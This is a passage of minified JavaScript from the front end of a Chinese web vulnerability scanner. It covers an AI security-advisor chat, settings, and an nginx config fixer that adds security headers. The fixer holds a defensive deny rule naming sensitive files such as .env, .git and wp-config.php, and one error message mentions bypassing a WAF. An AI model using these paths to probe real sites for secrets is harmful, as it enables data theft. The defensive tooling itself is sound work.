id="evo-mon-list"></div>',t+="</div>",z("提示:在弹窗中可创建监控","info")):e==="ai"?(t='<div class="ai-chat-wrap">',t+='  <div class="ai-status-bar" id="ai-status-bar"><span class="ai-status-dot pending"></span><span class="ai-status-text">检测中...</span></div>',t+='  <div class="ai-quick">',t+=`    <button class="ai-quick-btn" onclick="aiSend('我的网站最近有什么风险?')">我的风险</button>`,t+=`    <button class="ai-quick-btn" onclick="aiSend('怎么修 HSTS 缺失?')">修 HSTS</button>`,t+=`    <button class="ai-quick-btn" onclick="aiSend('我应该先修哪个问题?')">优先级</button>`,t+=`    <button class="ai-quick-btn" onclick="aiSend('解释一下 CSP 是什么')">CSP 解释</button>`,t+="  </div>",t+='  <div id="evo-ai-msgs" class="ai-msgs">',t+='    <div class="ai-msg bot">',t+='      <div class="ai-msg-avatar">顾问</div>',t+='      <div class="ai-msg-body">',t+='        <div class="ai-msg-name">安全顾问</div>',t+='        <div class="ai-msg-content">你好！我是Vuln Sentinel的安全顾问。<br><br>我可以帮你：<br>• 分析扫描报告与漏洞优先级<br>• 给出可执行的安全修复步骤<br>• 解释安全概念与配置示例<br>• 基于你的历史给出个性化建议<br><br>试试上方的快捷问题，或直接输入想了解的安全问题。</div>',t+="      </div>",t+="    </div>",t+="  </div>",t+='  <div class="ai-input-bar">',t+='    <textarea id="evo-ai-q" class="ai-input" rows="1" placeholder="想问什么…（Shift+Enter 换行）"></textarea>',t+='    <button class="ai-send-btn" id="ai-send-btn" onclick="aiAsk()">发送</button>',t+="  </div>",t+="</div>",setTimeout(function(){yd();let r=document.getElementById("evo-ai-q");r&&(r.addEventListener("keydown",function(a){a.key==="Enter"&&!a.shiftKey&&(a.preventDefault(),Dr())}),r.addEventListener("input",function(){this.style.height="auto",this.style.height=Math.min(this.scrollHeight,120)+"px"}))},100)):e==="team"?(t='<div class="evo-detail">',t+='  <div class="evo-detail-title">团队协作</div>',t+='  <div class="evo-detail-form">',t+='    <input id="team-name" class="evo-input" placeholder="团队名称" />',t+='    <button class="evo-btn" onclick="createTeam()">创建团队</button>',t+="  </div>",t+='  <div id="evo-team-list"></div>',t+="</div>"):e==="learning"&&(t='<div class="evo-detail">',t+='  <div class="evo-detail-title">智能学习洞察</div>',t+='  <div class="evo-empty">系统会基于您的历史扫描自动归纳模式、预测风险与生成建议</div>',t+="</div>");let i=document.getElementById("evolution-content"),s=document.createElement("div");s.className="evo-modal-bg",s.innerHTML='<div class="evo-modal"><div class="evo-modal-close" onclick="this.parentNode.parentNode.remove()">&times;</div>'+t+"</div>",i.appendChild(s)}function bd(){let e=document.getElementById("mon-url").value.trim(),t=parseInt(document.getElementById("mon-freq").value)||3600;if(!e){z("请输入 URL","error");return}fe("/api/monitors",{method:"POST",body:JSON.stringify({url:e,frequency:t})}).then(function(i){return i.json()}).then(function(i){i.id||i.monitor_id?(z("监控已创建","success"),an()):z("创建失败","error")}).catch(function(i){ve(i,"创建失败: "+i.message)})}function Dr(){let e=document.getElementById("evo-ai-q");if(!e)return;let t=e.value.trim();t&&$r(t)}let Ci=!1;function $r(e){if(Ci)return;let t=document.getElementById("evo-ai-q"),i=document.getElementById("evo-ai-msgs"),s=document.getElementById("ai-send-btn");if(!i)return;Ci=!0,i.innerHTML+='<div class="ai-msg user">  <div class="ai-msg-avatar user">我</div>  <div class="ai-msg-body">    <div class="ai-msg-content">'+he(e)+"</div>  </div></div>",t&&(t.value=""),s&&(s.disabled=!0,s.textContent="思考中…");let r="typing-"+Date.now();i.innerHTML+='<div class="ai-msg bot" id="'+r+'">  <div class="ai-msg-avatar">顾问</div>  <div class="ai-msg-body"><div class="ai-msg-content"><span class="ai-typing">...</span></div></div></div>',i.scrollTop=i.scrollHeight,fe("/api/ai/chat",{method:"POST",body:JSON.stringify({message:e})}).then(function(a){return a.json()}).then(function(a){let o=document.getElementById(r);o&&o.remove();let n=a&&a.response||a&&a.reply||a&&a.message||JSON.stringify(a),l="";if(a&&a.llm_used){let u=(a.llm_provider||"LLM").toUpperCase();l='<span class="ai-tag real">真 '+he(u)+"</span>"}else l='<span class="ai-tag local">本地规则</span>';i.innerHTML+='<div class="ai-msg bot">  <div class="ai-msg-avatar">顾问</div>  <div class="ai-msg-body">    <div class="ai-msg-name">安全顾问 '+l+'</div>    <div class="ai-msg-content">'+xd(n)+"</div>  </div></div>",i.scrollTop=i.scrollHeight}).catch(function(a){let o=document.getElementById(r);o&&o.remove(),i.innerHTML+='<div class="ai-msg bot">  <div class="ai-msg-avatar">顾问</div>  <div class="ai-msg-body"><div class="ai-msg-content">请求失败: '+he(a.message)+"</div></div></div>"}).finally(function(){Ci=!1,s&&(s.disabled=!1,s.textContent="发送")})}function yd(){let e=document.getElementById("ai-status-bar");e&&fetch("/api/ai/status").then(function(t){return t.json()}).then(function(t){!t||!t.success||(t.llm_enabled&&t.api_key_configured?e.innerHTML='<span class="ai-status-dot ok"></span><span class="ai-status-text">已连接真实 LLM · '+he(t.provider)+" / "+he(t.model)+"</span>":e.innerHTML='<span class="ai-status-dot local"></span><span class="ai-status-text">本地规则模式（未配置 LLM Key）</span>')}).catch(function(){e.innerHTML='<span class="ai-status-dot err"></span><span class="ai-status-text">无法获取安全顾问状态</span>'})}function xd(e){if(!e)return"";let t=String(e).split(/```/),i=[];for(let s=0;s<t.length;s++)if(s%2===1)i.push('<pre class="ai-code"><code>'+he(t[s])+"</code></pre>");else{let r=he(t[s]);r=r.replace(/`([^`\n]+)`/g,'<code class="ai-code-inline">$1</code>'),r=r.replace(/\*\*([^*]+)\*\*/g,"<strong>$1</strong>"),r.split(/\n\n+/).forEach(function(o){let n=o.replace(/\n/g," ").trim();n&&i.push("<p>"+n+"</p>")})}return i.join("")}function wd(){let e=document.getElementById("ai-chat");e&&(document.getElementById("ai-fab-badge"),e.classList.contains("show")?(e.classList.remove("show"),e.style.display=""):(e.classList.add("show"),e.style.display="",Sd(),setTimeout(function(){let t=document.getElementById("ai-input");t&&t.focus()},300)))}function st(e,t){let i=document.getElementById("ai-chat-body");if(!i)return null;let s=document.createElement("div");s.className="ai-msg "+(t||"bot");let r=kd(e||"");s.innerHTML=r;let a=s.querySelectorAll("pre");for(let o=0;o<a.length;o++)(function(n){let l=document.createElement("div");l.className="ai-code-block";let u=document.createElement("button");u.className="ai-code-copy",u.textContent="复制",u.onclick=function(){let g=n.textContent;if(navigator.clipboard)navigator.clipboard.writeText(g).then(function(){u.textContent="已复制",setTimeout(function(){u.textContent="复制"},1500)});else{let c=document.createElement("textarea");c.value=g,document.body.appendChild(c),c.select(),document.execCommand("copy"),document.body.removeChild(c),u.textContent="已复制",setTimeout(function(){u.textContent="复制"},1500)}},n.parentNode.insertBefore(l,n),l.appendChild(u),l.appendChild(n)})(a[o]);return i.appendChild(s),i.scrollTop=i.scrollHeight,t==="bot"&&(document.getElementById("ai-chat").classList.contains("show")||_d()),s}function kd(e){if(!e)return"";let t=e.replace(/&/g,"&amp;").replace(/</g,"&lt;").replace(/>/g,"&gt;"),i=[];return t=t.replace(/```([\s\S]*?)```/g,function(s,r){let a=r.replace(/^\n+|\n+$/g,"").split(`
`),o="";a.length>0&&/^(nginx|apache|javascript|python|bash|sql|html|css|json|java|php|ruby|go|rust)$/i.test(a[0].trim())&&(o=a[0].trim(),a=a.slice(1));let n=a.join(`
`),l=i.length;return i.push({code:n,lang:o}),"__CODE_BLOCK_"+l+"__"}),t=t.replace(/`([^`\n]+)`/g,'<code class="ai-inline-code">$1</code>'),t=t.replace(/\*\*([^*]+)\*\*/g,"<strong>$1</strong>"),t=t.replace(/^---\s*$/gm,'<hr class="ai-divider">'),t=t.replace(/(^|\n)((?:\s*[-*]\s+[^\n]+\n?)+)/g,function(s,r,a){let n=a.trim().split(`
`).filter(function(l){return l.trim()}).map(function(l){return"<li>"+l.replace(/^\s*[-*]\s+/,"")+"</li>"}).join("");return r+'<ul class="ai-list">'+n+"</ul>"}),t=t.replace(/(^|\n)((?:\s*\d+\.\s+[^\n]+\n?)+)/g,function(s,r,a){let n=a.trim().split(`
`).filter(function(l){return l.trim()}).map(function(l){return"<li>"+l.replace(/^\s*\d+\.\s+/,"")+"</li>"}).join("");return r+'<ol class="ai-list ol">'+n+"</ol>"}),t=t.replace(/__CODE_BLOCK_(\d+)__/g,function(s,r){let a=i[parseInt(r)];return'<div class="ai-code-wrap">'+(a.lang?'<span class="ai-code-lang">'+a.lang+"</span>":"")+"<pre><code>"+a.code+"</code></pre></div>"}),t=t.replace(/\n/g,"<br>"),t}let ti=0;function _d(){ti++;let e=document.getElementById("ai-fab-badge");e&&(e.textContent=ti>99?"99+":String(ti),e.style.display="")}function Sd(){ti=0;let e=document.getElementById("ai-fab-badge");e&&(e.style.display="none",e.textContent="0")}function Ed(){let e=document.getElementById("ai-chat-body");if(!e)return null;let t=document.createElement("div");return t.className="ai-msg bot ai-typing-wrap",t.innerHTML='<span class="ai-typing"><span></span><span></span><span></span></span>',e.appendChild(t),e.scrollTop=e.scrollHeight,t}let Kt=!1;async function Ur(){if(Kt)return;let e=document.getElementById("ai-input"),t=(e.value||"").trim();if(!t)return;if(Kt=!0,st(t,"user"),e.value="",!le()){st("请先登录后再使用安全顾问。登录后我还能根据你的扫描历史给出个性化建议。","bot"),Kt=!1;return}let i=Ed();try{let s=qr(),r={message:t};s.api_key&&(r.api_key=s.api_key,r.provider=s.provider,r.model=s.model,r.use_llm=s.use_llm!==!1);let a=await Os(r);i&&i.parentNode&&i.remove(),a._status>=200&&a._status<300?st(a.reply||"（无回复）","bot"):a._status===429?st("你问得太快啦，让我歇一会儿～ 1 分钟后再试试吧！","bot"):a._status===401||a._status===403?(qi(),st("登录状态好像过期了，刷新一下页面重新登录试试？","bot")):st(`抱歉，我刚才处理出现了问题。你再说一遍刚才的问题好吗？

（错误：`+he(Dt(a))+"）","bot")}catch{i&&i.parentNode&&i.remove(),st(`网络连接出现问题，检查一下网络连接再试试？

如果问题一直出现，可以刷新页面试试。`,"bot")}finally{Kt=!1}}function zd(e){let t=document.getElementById("ai-input");t&&(t.value=e),Ur()}function on(e){let t=e&&(e.message||e.error||e.detail)||String(e)||"未知错误";return/timeout|timed out/i.test(t)?"网络连接超时，请检查 URL 是否可访问":/dns|getaddrinfo|Name or service not known/i.test(t)?"域名解析失败，请检查域名是否正确":/403|forbidden/i.test(t)?"目标站点拒绝访问，可能需要授权或绕过 WAF":/404|not found/i.test(t)?"目标页面不存在，请检查 URL 路径":/ssl|certificate|handshake/i.test(t)?"SSL/TLS 握手失败，证书可能无效或过期":/refused|connect/i.test(t)?"连接被拒绝，目标站点可能不可达":/failed to fetch|networkerror|网络请求失败|无法连接扫描服务/i.test(t)?"无法连接本地扫描服务，请重新打开安装包，或先运行 start.bat":/authorized|授权/i.test(t)?"请先勾选「我已获得授权扫描此目标」":/rate|limit|频率/i.test(t)?"扫描频率超限，请稍后再试":t.length>60?t.substring(0,60)+"...":t}window.friendlyError=on;Pr(function(){lt();try{oi()}catch(e){console.warn("loadAuthChallenge error:",e)}setInterval(lt,6e4);try{}catch(e){console.warn("initScanPage error:",e)}});function Cd(){try{let e=`server {
    listen 80;
    server_name example.com www.example.com;
    root /var/www/html;
    index index.html index.php;

    location / {
        try_files $uri $uri/ =404;
    }

    location ~ \\.php$ {
        fastcgi_pass unix:/run/php/php-fpm.sock;
        fastcgi_param SCRIPT_FILENAME $document_root$fastcgi_script_name;
        include fastcgi_params;
    }

    access_log /var/log/nginx/access.log;
    error_log /var/log/nginx/error.log;
}`,t=document.getElementById("fixer-input");t&&(t.value=e),z("已载入示例服务器配置")}catch(e){console.error("loadSampleConfig error:",e),z("加载示例配置失败: "+(e.message||String(e)),"error")}}function Id(){try{if(!confirm("确定要清空当前配置内容吗？"))return;let e=document.getElementById("fixer-input"),t=document.getElementById("fixer-result");e&&(e.value=""),t&&(t.innerHTML=""),z("已清空")}catch(e){console.error("clearFixer error:",e),z("清空失败: "+(e.message||String(e)),"error")}}function Td(){An("fixer-analyze-btn",!0),setTimeout(function(){An("fixer-analyze-btn",!1)},600);let e=document.getElementById("fixer-input");if(!e)return;let t=e.value.trim();if(!t){z("请先输入或粘贴服务器配置");return}try{let i=Ld(t);Ni=i,Bd(i,t)}catch(i){console.error("analyzeFixer error:",i);let s=document.getElementById("fixer-result");s&&(s.innerHTML='<div class="card"><p style="color:var(--danger)">分析失败: '+he(i.message||String(i))+"</p></div>")}}function Ld(e){let t=[];e.split(`
`),/Strict-Transport-Security/i.test(e)||t.push({name:"HSTS 未配置",severity:"high",reason:"未设置 Strict-Transport-Security 头，浏览器不会强制使用 HTTPS，可能导致降级攻击。",fix:'add_header Strict-Transport-Security "max-age=31536000; includeSubDomains" always;'}),/Content-Security-Policy/i.test(e)||t.push({name:"CSP 未配置",severity:"high",reason:"未设置 Content-Security-Policy 头，网站容易受到 XSS 攻击和数据注入。",fix:`add_header Content-Security-Policy "default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline'; img-src 'self' data:; font-src 'self'; connect-src 'self'; frame-ancestors 'none'" always;`}),/X-Frame-Options/i.test(e)||t.push({name:"X-Frame-Options 未配置",severity:"medium",reason:"未设置 X-Frame-Options 头，网站可能被嵌入到恶意页面的 iframe 中进行点击劫持攻击。",fix:'add_header X-Frame-Options "DENY" always;'}),/X-Content-Type-Options/i.test(e)||t.push({name:"X-Content-Type-Options 未配置",severity:"medium",reason:"未设置 X-Content-Type-Options 头，浏览器可能进行 MIME 类型嗅探，导致安全问题。",fix:'add_header X-Content-Type-Options "nosniff" always;'}),/Referrer-Policy/i.test(e)||t.push({name:"Referrer-Policy 未配置",severity:"low",reason:"未设置 Referrer-Policy 头，可能泄露敏感 URL 信息给第三方网站。",fix:'add_header Referrer-Policy "strict-origin-when-cross-origin" always;'}),/Permissions-Policy/i.test(e)||t.push({name:"Permissions-Policy 未配置",severity:"low",reason:"未设置 Permissions-Policy 头，浏览器可能允许不必要的权限访问（摄像头、麦克风等）。",fix:'add_header Permissions-Policy "camera=(), microphone=(), geolocation=(), payment=()" always;'});let i=/listen\s+443/i.test(e),s=/return\s+301\s+https/i.test(e)||/rewrite.*https/i.test(e);!i&&!s&&/listen\s+80/i.test(e)&&t.push({name:"HTTP 到 HTTPS 跳转未配置",severity:"high",reason:"仅监听 HTTP 80 端口且未配置 HTTPS 跳转，所有通信为明文传输。",fix:`server {
    listen 80;
    server_name _;
    return 301 https://$host$request_uri;
}`}),/\.env|deny\s+all|location.*\.(env|git|sql|zip|bak)/i.test(e)||t.push({name:"敏感文件拦截未配置",severity:"high",reason:"未配置敏感文件访问拦截规则，.env、.git、.sql 等文件可能被直接访问。",fix:`location ~ /(.env|.git|.gitignore|.*.sql|.*.zip|.*.tar.gz|.*.bak|.*.log|wp-config.php) {
    deny all;
    return 403;
}`});let r=e,a=[],o=[];if(t.forEach(function(l){l.name==="敏感文件拦截未配置"?o.push(l.fix):l.name!=="HTTP 到 HTTPS 跳转未配置"&&a.push(l.fix)}),a.length>0||o.length>0){let l=r.lastIndexOf("}");if(l>0){let u=r.substring(0,l),g=r.substring(l);a.length>0&&a.forEach(function(c){u+="    "+c+`
`}),o.length>0&&o.forEach(function(c){c.split(`
`).forEach(function(v){v.trim()&&(u+="    "+v.trim()+`
`)})}),r=u+g}}let n=Ad(e,r);return{issues:t,fixed:r,diff:n}}function Ad(e,t){let i=e.split(`
`),s=t.split(`
`),r=[],a=!1;for(let o=0;o<s.length;o++)o<i.length?i[o]!==s[o]?(a||(r.push({type:"context",text:"..."}),a=!0),r.push({type:"add",text:"+ "+s[o]})):(a&&o>0&&(r.push({type:"context",text:"..."}),a=!1),r.push({type:"context",text:"  "+s[o]})):r.push({type:"add",text:"+ "+s[o]});return r}function Bd(e,t){try{e=e||{issues:[],fixed:"",diff:[]},e.issues=e.issues||[],e.diff=e.diff||[];let i="",s=0,r=0,a=0;e.issues.forEach(function(n){n.severity==="high"?s++:n.severity==="medium"?r++:a++}),i+='<div class="card fade-in-up">',i+='<div class="card-title">检测结果</div>',i+='<div class="risk-stats" style="margin-bottom:0">',i+='<div class="risk-stat high"><div class="num">'+s+'</div><div class="label">高严重</div></div>',i+='<div class="risk-stat medium"><div class="num">'+r+'</div><div class="label">中严重</div></div>',i+='<div class="risk-stat low"><div class="num">'+a+'</div><div class="label">低严重</div></div>',i+="</div></div>",i+='<div class="card fade-in-up" style="animation-delay:0.1s">',i+='<div class="card-title">修复点清单</div>',e.issues.forEach(function(n){i+='<div class="issue-item">',i+='<span class="issue-severity '+n.severity+'">'+(n.severity==="high"?"高":n.severity==="medium"?"中":"低")+"</span>",i+="<div>",i+="<strong>"+he(n.name)+"</strong>",i+='<p class="issue-reason">'+he(n.reason)+"</p>",i+="</div></div>"}),i+="</div>",i+='<div class="card fade-in-up" style="animation-delay:0.2s">',i+='<div class="card-title">修复前后对比</div>',i+='<div class="compare-grid">',i+='<div class="compare-col"><h4><span class="dot red"></span>修复前</h4>',i+='<textarea class="compare-textarea" readonly>'+he(t)+"</textarea></div>",i+='<div class="compare-col"><h4><span class="dot green"></span>修复后 <button class="copy-btn-sm" onclick="copyFixedConfig(this)" data-state="idle" aria-label="复制修复后配置">复制</button></h4>',i+='<textarea class="compare-textarea fixed-textarea" readonly>'+he(e.fixed)+"</textarea></div>",i+="</div></div>",i+='<div class="card fade-in-up" style="animation-delay:0.3s">',i+='<div class="card-title">Diff 展示</div>',i+='<div class="diff-container">',e.diff.forEach(function(n){i+='<div class="diff-line '+n.type+'">'+he(n.text)+"</div>"}),i+="</div></div>",i+='<div class="card fade-in-up" style="animation-delay:0.4s">',i+='<div class="card-title">操作</div>',i+='<div class="fixer-btns">',i+='<button class="fixer-btn success" onclick="copyFixerResult()">复制修复后配置</button>',i+='<button class="fixer-btn primary" onclick="downloadNginxConf()">下载服务器配置文件</button>',i+='<button class="fixer-btn success" onclick="downloadRepairReport()">下载修复报告包</button>',i+="</div></div>";let o=document.getElementById("fixer-result");o&&(o.innerHTML=i)}catch(i){console.error("renderFixerResult error:",i);let s=document.getElementById("fixer-result");s&&(s.innerHTML='<div class="card"><p style="color:var(--danger)">渲染失败: '+he(i.message||String(i))+"</p></div>")}}function Od(){let e=document.querySelector("#fixer-result .compare-col:last-child textarea");if(!e)return;let t=e.value,i=new Blob([t],{type:"text/plain;charset=utf-8"}),s=URL.createObjectURL(i),r=document.createElement("a");r.href=s,r.download="Nginx 配置文件",document.body.appendChild(r),r.click(),document.body.removeChild(r),URL.revokeObjectURL(s),z("服务器配置文件已下载")}function Md(){if(!Ni){z("请先分析配置");return}let e=Ni,t=`=== 漏洞哨兵修复报告 ===
`;t+="生成时间："+new Date().toLocaleString("zh-CN")+`

`,t+=`--- 原始风险 ---
`,e.issues.forEach(function(a,o){t+=o+1+". ["+a.severity.toUpperCase()+"] "+a.name+`
`,t+="   原因："+a.reason+`
`}),t+=`
--- 修复项 ---
`,e.issues.forEach(function(a,o){t+=o+1+". "+a.name+`：已修复
`}),t+=`
--- 修复后配置 ---
`,t+=e.fixed+`
`,t+=`
--- 复测建议 ---
`,t+=`1. 使用 curl -I 检查响应头是否包含安全头
`,t+=`2. 访问 /.env 等敏感路径应返回 403
`,t+=`3. 使用 SSL Labs 检测 HTTPS 配置
`,t+=`4. 检查 Content-Security-Policy 是否生效
`;let i=new Blob([t],{type:"text/plain;charset=utf-8"}),s=URL.createObjectURL(i),r=document.createElement("a");r.href=s,r.download="repair-report.txt",document.body.appendChild(r),r.click(),document.body.removeChild(r),URL.revokeObjectURL(s),z("修复报告已下载")}function Rd(e,t){if(t)try{let i=decodeURIComponent(atob(t));Fd(i),z("已复制到剪贴板")}catch{z("复制失败")}}function Fd(e){if(navigator.clipboard&&navigator.clipboard.writeText)navigator.clipboard.writeText(e);else{let t=document.createElement("textarea");t.value=e,t.style.position="fixed",t.style.left="-9999px",document.body.appendChild(t),t.select(),document.execCommand("copy"),document.body.removeChild(t)}}function Pd(e){document.querySelectorAll(".profile-tab").forEach(function(i){i.style.display="none"});let t=document.getElementById("profile-tab-"+e);t&&(t.style.display="block",t.scrollIntoView({behavior:"smooth",block:"start"})),e==="history"&&typeof window.renderScanHistory=="function"&&window.renderScanHistory(),e==="monitor"&&typeof window.renderMonitorTargets=="function"&&window.renderMonitorTargets(),e==="ai-config"&&Wr(),e==="alerts"&&Vi(),e==="notifications"&&wa(),e==="credits"&&Gi(),e==="admin-logs"&&it(),e==="scan-tasks"&&ir()}function Hd(e,t){let i=document.getElementById("setting-"+t);if(!i)return;let s=i.dataset.enabled==="true";i.dataset.enabled=s?"false":"true",i.classList.toggle("on",!s);let r=!s;t==="darkMode"&&(r?(document.documentElement.setAttribute("data-theme","dark"),(function(){try{localStorage.setItem("vs_dark","1")}catch{}})()):(document.documentElement.removeAttribute("data-theme"),(function(){try{localStorage.removeItem("vs_dark")}catch{}})()),typeof window.updateThemeIcon=="function"&&window.updateThemeIcon(r)),t==="auto-save"&&(function(){try{localStorage.setItem("vs_autosave",r?"1":"0")}catch{}})(),t==="notify"&&(function(){try{localStorage.setItem("vs_notify",r?"1":"0")}catch{}})(),z("设置已更新")}function qr(){try{let e=localStorage.getItem("vs_ai_config");if(e)return JSON.parse(e)}catch{}return{api_key:"",provider:"openai",model:"",use_llm:!0}}function jd(){let e=document.getElementById("ai-config-apikey").value.trim(),t=document.getElementById("ai-config-provider").value,i=document.getElementById("ai-config-model").value.trim(),s=document.getElementById("setting-useLLM").dataset.enabled==="true",r={api_key:e,provider:t,model:i,use_llm:s};try{localStorage.setItem("vs_ai_config",JSON.stringify(r)),z("安全顾问配置已保存")}catch(a){z("保存失败："+(a.message||"浏览器存储受限"),"error")}}function Nd(){try{localStorage.removeItem("vs_ai_config"),document.getElementById("ai-config-apikey").value="",document.getElementById("ai-config-provider").value="openai",document.getElementById("ai-config-model").value="";let e=document.getElementById("setting-useLLM");e&&(e.dataset.enabled="true",e.textContent="已开启",e.style.color="var(--success)"),z("安全顾问配置已清除")}catch{}}function Dd(e){let t=document.getElementById("setting-"+(e==="useLLM"?"useLLM":e));if(!t)return;let i=t.dataset.enabled==="true";t.dataset.enabled=i?"false":"true",t.classList.toggle("on",!i)}function $d(){let e=document.getElementById("ai-config-apikey"),t=document.getElementById("ai-config-eye");!e||!t||(e.type==="password"?(e.type="text",t.textContent="隐藏"):(e.type="password",t.textContent="显示"))}function Wr(){let e=qr(),t=document.getElementById("ai-config-apikey"),i=document.getElementById("ai-config-provider"),s=document.getElementById("ai-config-model"),r=document.getElementById("setting-useLLM");if(t&&(t.value=e.api_key||""),i&&(i.value=e.provider||"openai"),s&&(s.value=e.model||""),r){let a=e.use_llm!==!1;r.dataset.enabled=a?"true":"false",r.classList.toggle("on",a)}}let at=null;function Zr(){try{if(window.__TAURI__||window.__TAURI_INTERNALS__)return}catch{}if(window.matchMedia&&window.matchMedia("(display-mode: standalone)").matches||document.getElementById("pwa-install-banner"))return;let e=document.createElement("div");e.id="pwa-install-banner",e.style.cssText="position:fixed;left:16px;right:16px;bottom:16px;z-index:9998;background:#1e293b;color:#fff;border:1px solid rgba(115,201,144,0.35);border-radius:12px;padding:12px 14px;box-shadow:0 14px 32px rgba(0,0,0,0.28);display:flex;gap:12px;align-items:center;justify-content:space-between;flex-wrap:wrap",e.innerHTML='<div style="min-width:220px;flex:1"><div style="font-size:13px;font-weight:700;margin-bottom:2px">安装为桌面应用</div><div style="font-size:12px;color:#cbd5e1;line-height:1.5">把漏洞哨兵加入桌面或开始菜单，像 App 一样直接打开。</div></div><div style="display:flex;gap:8px;flex-wrap:wrap"><button id="pwa-install-btn" style="background:#73c990;color:#0f172a;border:none;padding:8px 14px;border-radius:8px;font-weight:700;cursor:pointer">立即安装</button><button id="pwa-install-close" style="background:transparent;color:#cbd5e1;border:1px solid rgba(203,213,225,0.28);padding:8px 14px;border-radius:8px;cursor:pointer">稍后</button></div>',document.body.appendChild(e);var t=document.getElementById("pwa-install-close"),i=document.getElementById("pwa-install-btn");t&&t.addEventListener("click",function(){e.remove();try{localStorage.setItem("vs_pwa_banner_hidden","true")}catch{}}),i&&i.addEventListener("click",async function(){at?(at.prompt(),await at.userChoice,at=null):z("当前不支持浏览器安装提示。","info"),e.remove();try{localStorage.setItem("vs_pwa_banner_hidden","true")}catch{}})}window.addEventListener("beforeinstallprompt",function(e){e.preventDefault(),at=e;try{if(localStorage.getItem("vs_pwa_banner_hidden")==="true")return}catch{}Zr()});window.addEventListener("appinstalled",function(){at=null;const e=document.getElementById("pwa-install-banner");e&&e.remove()});Pr(function(){let e=Oe("app");if(e&&cn){e.innerHTML=cn;try{Di(localStorage.getItem("vs_locale")||"zh-CN")}catch{Di("zh-CN")}}try{cd()}catch(c){console.warn("initAuthCheckboxBinding error:",c)}try{at&&localStorage.getItem("vs_pwa_banner_hidden")!=="true"&&Zr()}catch{}ls().then(function(c){let p=c&&c.data||c||{};p.stripe_publishable_key&&(window.__STRIPE_PUBLISHABLE_KEY__=p.stripe_publishable_key),p.public_base_url&&(window.__PUBLIC_BASE_URL__=p.public_base_url)}).catch(function(){});let t=Oe("skeleton-screen");t&&t.classList.add("hidden"),setTimeout(function(){t&&(t.style.display="none")},350);try{Hr()}catch{}let i={quick:"约 1-2 秒 · 仅响应头",standard:"约 3-5 秒 · 推荐",deep:"约 10+ 秒 · 含攻击测试"};document.querySelectorAll(".scan-depth-opt").forEach(function(c){c.addEventListener("click",function(p){p.preventDefault();let v=this.getAttribute("data-value"),b=this.querySelector('input[type="radio"]');b&&(b.checked=!0,b.dispatchEvent(new Event("change",{bubbles:!0}))),document.querySelectorAll(".scan-depth-opt").forEach(function(m){m.classList.remove("active"),m.style.background="var(--bg)",m.style.color="var(--text)"}),this.classList.add("active"),this.style.background="var(--primary)",this.style.color="#fff";let h=document.getElementById("depth-hint");h&&(h.textContent=i[v]||"约 3-5 秒 · 推荐")})});try{typeof window.updateProfileStats=="function"&&window.updateProfileStats()}catch(c){console.warn("updateProfileStats error:",c)}try{kt()}catch(c){console.warn("updateAuthUI error:",c)}try{typeof window.loadDashboard=="function"&&window.loadDashboard()}catch(c){console.warn("loadDashboard error:",c)}try{Wr()}catch(c){console.warn("renderAIConfig error:",c)}try{let c=document.getElementById("setting-notify");if(c){let p=localStorage.getItem("vs_notify")!=="0";c.dataset.enabled=p?"true":"false",c.classList.toggle("on",p)}}catch{}le()&&typeof window.loadTrendChart=="function"&&window.loadTrendChart(30),le()&&fe("/api/history?limit=1").then(function(c){c.status===401&&typeof z=="function"&&z("登录已过期，请重新登录")}).catch(function(){});try{if(localStorage.getItem("vs_dark")==="1"){document.documentElement.setAttribute("data-theme","dark");let c=Oe("setting-darkMode");c&&(c.dataset.enabled="true",c.textContent="已开启",c.style.color="var(--success)"),r(!0)}}catch{}function s(){let c=document.documentElement.getAttribute("data-theme")==="dark";if(c){document.documentElement.removeAttribute("data-theme");try{localStorage.removeItem("vs_dark")}catch{}let p=Oe("setting-darkMode");p&&(p.dataset.enabled="false",p.textContent="未开启",p.style.color="var(--text-lighter)"),z("已切换至亮色模式")}else{document.documentElement.setAttribute("data-theme","dark");try{localStorage.setItem("vs_dark","1")}catch{}let p=Oe("setting-darkMode");p&&(p.dataset.enabled="true",p.textContent="已开启",p.style.color="var(--success)"),z("已切换至暗色模式")}r(!c)}window.toggleThemeQuick=s;function r(c){let p=Oe("theme-icon");p&&(c?p.innerHTML='<path d="M21 12.79A9 9 0 1 1 11.21 3 7 7 0 0 0 21 12.79z"/>':p.innerHTML='<circle cx="12" cy="12" r="5"/><path d="M12 1v2M12 21v2M4.22 4.22l1.42 1.42M18.36 18.36l1.42 1.42M1 12h2M21 12h2M4.22 19.78l1.42-1.42M18.36 5.64l1.42-1.42"/>')}window.updateThemeIcon=r;let a=Oe("login-password");a&&a.addEventListener("keydown",function(c){c.key==="Enter"&&Bn()});let o=Oe("reg-email"),n=Oe("reg-password"),l=Oe("reg-password2");o&&o.addEventListener("keydown",function(c){c.key==="Enter"&&Xt()}),n&&n.addEventListener("keydown",function(c){c.key==="Enter"&&Xt()}),l&&l.addEventListener("keydown",function(c){c.key==="Enter"&&Xt()});let u=Oe("scan-url");u&&u.addEventListener("keydown",function(c){if(c.key!=="Enter")return;let p=document.getElementById("auth-check-step1");p&&p.checked&&le()?typeof window.startScanDirect=="function"&&window.startScanDirect():typeof window.goVerifyStep2=="function"&&window.goVerifyStep2()}),document.addEventListener("keydown",function(c){if(c.key==="Escape"){let p=document.getElementById("ai-chat");if(p&&p.classList.contains("show")){p.classList.remove("show"),p.style.display="";return}document.querySelectorAll('.modal.show, [id$="-modal"][style*="display: block"]').forEach(function(b){b.style.display="none",b.classList.remove("show")})}if((c.ctrlKey||c.metaKey)&&c.key==="k"){c.preventDefault();let p=document.getElementById("scanUrl")||document.getElementById("scan-url");p&&(p.focus(),p.select())}if((c.ctrlKey||c.metaKey)&&c.key==="/"){c.preventDefault();let p=document.querySelector('[onclick*="aiChat" i], [onclick*="openAiAdvisor" i], [onclick*="showAiChat" i], #ai-advisor-btn, .ai-advisor-fab');p||(p=document.querySelector('button[aria-label*="安全顾问" i], button[aria-label*="AI" i]')),p?p.click():typeof window.toggleAiChat=="function"?window.toggleAiChat():typeof window.openAiAdvisor=="function"&&window.openAiAdvisor()}});function g(){document.querySelectorAll(".counter[data-count]").forEach(function(p){let v=parseInt(p.getAttribute("data-count"),10),b=p.getAttribute("data-suffix")||"",h=1200,m=0,y=null;function x(w){y||(y=w);let 